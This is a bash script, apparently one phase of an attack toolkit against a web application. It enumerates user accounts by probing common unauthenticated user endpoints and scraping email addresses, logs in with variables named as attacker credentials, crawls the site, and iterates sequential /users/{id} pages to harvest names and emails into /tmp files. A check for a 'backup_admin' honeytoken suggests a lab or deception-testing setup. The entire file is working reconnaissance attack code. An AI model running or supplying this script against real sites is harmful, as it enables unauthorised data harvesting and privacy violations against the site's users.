#!/bin/bash
# フェーズ1: ユーザー列挙
# 認証なし・あり両方で、クロールで発見したエンドポイントからユーザー情報を収集

source "$(dirname "$0")/common.sh"

log "=== ユーザー列挙 ==="

# Step1: 認証なしでよくある公開エンドポイントを探す
log "Step1: 認証なしでユーザー情報が取れるエンドポイントを探索..."
CANDIDATE_PATHS=(
    "/users" "/api/users" "/api/v1/users" "/members" "/people"
    "/api/members" "/users.json" "/api/users.json"
)
FOUND_USER_PATHS=()
for path in "${CANDIDATE_PATHS[@]}"; do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL$path")
    if [ "$CODE" = "200" ]; then
        ok "ユーザーエンドポイント発見（認証なし）: $path (HTTP $CODE)"
        FOUND_USER_PATHS+=("$path")
        # メールアドレスを抽出
        EMAILS=$(curl -s "$BASE_URL$path" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u)
        [ -n "$EMAILS" ] && ok "メールアドレス発見:" && echo "$EMAILS"
    fi
    sleep 0.2
done
sleep_delay

# Step2: ログインして認証済みクロールでユーザーURLを発見
CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)
log "Step2: ログインしてサイトをクロール..."
STATUS=$(login "$EMAIL" "$PASS")
ok "ログイン: HTTP $STATUS"
sleep_delay

crawl_site

# クロール結果からユーザー関連URLを発見
log "Step3: クロール結果からユーザー関連URLを抽出..."
USER_PATHS=$(find_urls_matching "/users")
if [ -n "$USER_PATHS" ]; then
    ok "ユーザー関連URL発見:"
    echo "$USER_PATHS"
fi
sleep_delay

# Step4: ユーザー一覧が存在すればメールアドレスを収集
for path in $(echo "$USER_PATHS" | grep -E '^/users$'); do
    log "ユーザー一覧を取得: $path"
    BODY=$(get "$path")
    EMAILS=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u)
    if [ -n "$EMAILS" ]; then
        ok "発見したメールアドレス:"
        echo "$EMAILS"
        echo "$EMAILS" > /tmp/found_emails.txt
    fi
done
sleep_delay

# Step5: IDを連番で総当たり（クロールで発見したユーザー系パスを元に）
log "Step4: ID連番スキャン（/users/{id} パターン）..."
FOUND_USERS=()
for i in $(seq 1 20); do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/users/$i")
    if [ "$CODE" = "200" ]; then
        BODY=$(get "/users/$i")
        NAME=$(echo "$BODY" | grep -oP '<h[123][^>]*>\K[^<]+' | head -1 | xargs)
        EMAIL_FOUND=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | head -1)
        ok "ユーザー発見: id=$i name='$NAME' email='$EMAIL_FOUND'"
        FOUND_USERS+=("$i:$EMAIL_FOUND")
        if echo "$EMAIL_FOUND" | grep -qi "backup_admin"; then
            warn "!!! ハニートークン発見: backup_admin (id=$i) !!!"
        fi
    fi
    sleep 0.2
done

log "列挙完了: ${#FOUND_USERS[@]} ユーザー発見"
printf '%s\n' "${FOUND_USERS[@]}" > /tmp/found_users.txt
ok "ユーザー情報を /tmp/found_users.txt に保存"
